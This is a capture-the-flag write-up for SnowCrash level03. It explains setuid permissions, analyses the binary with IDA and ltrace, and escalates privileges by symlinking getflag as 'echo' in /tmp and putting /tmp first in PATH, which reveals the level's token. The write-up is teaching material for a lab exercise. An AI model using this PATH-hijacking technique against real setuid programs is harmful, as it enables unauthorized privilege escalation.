# Abstract
```console
level03@SnowCrash:~$ ln -s /bin/getflag /tmp/echo
level03@SnowCrash:~$ export PATH="/tmp:$PATH"
level03@SnowCrash:~$ ./level03
Check flag.Here is your token : qi0maab88jeaj46qoumi7maus
```

***

# Steps

## Initial indications

```console
level03@SnowCrash:~$ ls -l
total 12
-rwsr-sr-x 1 flag03 level03 8627 Mar  5  2016 level03
```

```console
level03@SnowCrash:~$ find / -name flag03 -print 2>/dev/null
level03@SnowCrash:~$
```

When checking the content of _level03_ home folder with `ls -l`, we can see the file `level03` and its permissions.

It is noticeable that the file does not have the usual permissions that we have come to know so far, but instead of the `x` for the __owner__ and the __group__ permissions, we can see an `s` (setuid bit). This means, that the binary will executed with the owners userid, not matter who starts the executions. [[1]](https://unix.stackexchange.com/questions/118853/what-does-the-s-attribute-in-file-permissions-mean), [[2]](https://linuxjourney.com/lesson/file-permissions), [[3]](https://linuxhint.com/special-permissions-suid-guid-sticky-bit/)

As the owner is _flag03_ we will try to use this binary to somehow get access to the command **getflag**, which should then hopefully also be executed as user _flag03_.

## Binary analysis

First we want to see, what happens when we execute the file. The output is as follows:

```console
level03@SnowCrash:~$ ./level03
Exploit me
```

To further analyze the executable file we are going to copy it now to our host machine with [scp](https://github.com/hennneh/snow-crash/wiki/General-Information#scp).

```console
~$ scp -P 4242 level03@192.168.178.44:level03 .
```

There are several options for analyzing a binary file, like deserialize data, analyze the binary data or reverse engineer the application. [[4]](https://stackoverflow.com/questions/1026066/how-to-analyze-binary-file)

We have chosen the approach of having a look at the binary content via an import to [IDA](https://github.com/hennneh/snow-crash/wiki/Tools-Used#ida):

![image](https://user-images.githubusercontent.com/64751701/206748130-7c1f09c4-3230-4a4d-9e6b-86c7e26bcdd4.png)

We can see the functions used (red box on the right), which confirm that we are operating here with the owner's id.
The highlighted text string (red box on the left) shows that we are using the absolute path to call our `env` variables, but also to `echo` the string "Exploit me". This matches the output we saw when running the file.

## Absolute path exploit

The `env` command is not of utmost importance here (at maximum as a hint to look at the environmental variables), due to its call with an absolute path. But this is not the case for the `echo` command. We therefore can try a Linux privilege escalation using the `$PATH` environmental variable. [[5]](https://www.hackingarticles.in/linux-privilege-escalation-using-path-variable/), [[6]](https://medium.com/r3d-buck3t/hijacking-relative-paths-in-suid-programs-fed804694e6e)

For this we would need to redirect our `echo` command to the command `getflag`. `getflag` will then be executed as _flag03_, due to the SUID bit permission on executable _level03_ with the given file owner _flag03_.
A simple [symbolic link](https://github.com/hennneh/snow-crash/wiki/Commands-Tools#ln) on a file called echo to the absolute path of `getflag`.

```console
level03@SnowCrash:~$ ln -s /bin/getflag /tmp/echo
```

When not providing the absolute path when using a command, the environmental variable `$PATH` goes through every defined path for executables that it stores. It goes from left to right an stops once the executable (that has the same name as the command) is found. Then the command will be executed from this specific path folder.
In our case the `$PATH` variable looks as follows:

```console
level03@SnowCrash:~$ echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games
```

So if we want out version of `echo` to be called, we need to inject the folder `/tmp` into the first place of our `$PATH` variable.
    
```console
level03@SnowCrash:~$ export PATH="/tmp:$PATH"
level03@SnowCrash:~$ echo $PATH
/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games
```

Now we just have to run the binary `level03`.

```console
level03@SnowCrash:~$ ./level03
Check flag.Here is your token : qi0maab88jeaj46qoumi7maus
```

***

# Sources

[1] https://unix.stackexchange.com/questions/118853/what-does-the-s-attribute-in-file-permissions-mean

[2] https://linuxjourney.com/lesson/file-permissions

[3] https://linuxhint.com/special-permissions-suid-guid-sticky-bit/

[4] https://stackoverflow.com/questions/1026066/how-to-analyze-binary-file

[5] https://www.hackingarticles.in/linux-privilege-escalation-using-path-variable/

[6] https://medium.com/r3d-buck3t/hijacking-relative-paths-in-suid-programs-fed804694e6e


***

# Appendix

irrelevant, but interesting -> https://www.oreilly.com/library/view/ssh-the-secure/0596008953/apes12.html

also irrelevant -> https://www.commandlinux.com/man-page/man1/lesspipe.1.html

also irrelevant -> https://forum.ubuntuusers.de/topic/was-ist-initrd.img/

also irrelevant -> https://manpages.ubuntu.com/manpages/trusty/man1/rofs.1.html

also irrelevant, but maybe cool for level 4 and 12 -> https://askubuntu.com/questions/381211/what-is-the-loop-partition-in-ubuntu

fixing error with ln command -> https://unix.stackexchange.com/questions/79132/invalid-cross-device-link-while-hardlinking-in-the-same-file-system

## Using [ltrace](https://man7.org/linux/man-pages/man1/ltrace.1.html#:~:text=ltrace%20is%20a%20program%20that,calls%20executed%20by%20the%20program.) to analyze the binary (as alternative to ida)

```console
level03@SnowCrash:~$ ltrace ./level03 
__libc_start_main(0x80484a4, 1, 0xbffff7e4, 0x8048510, 0x8048580 <unfinished ...>
getegid()                                                   = 2003
geteuid()                                                   = 2003
setresgid(2003, 2003, 2003, 0xb7e5ee55, 0xb7fed280)         = 0
setresuid(2003, 2003, 2003, 0xb7e5ee55, 0xb7fed280)         = 0
system("/usr/bin/env echo Exploit me"Exploit me
 <unfinished ...>
--- SIGCHLD (Child exited) ---
<... system resumed> )                                      = 0
+++ exited (status 0) +++
```

see highlighted light blue text string

-> also see strace

## Using Hexeditor to analyze the binary (as alternative to ida)

https://www.geeksforgeeks.org/top-10-hex-editors-for-linux/

[Online hex editor](https://hexed.it/) that gives the following result:

![image](https://user-images.githubusercontent.com/64751701/206752662-cdb0dc2b-4e0c-454f-bce5-42bd2b152206.png)

see red box

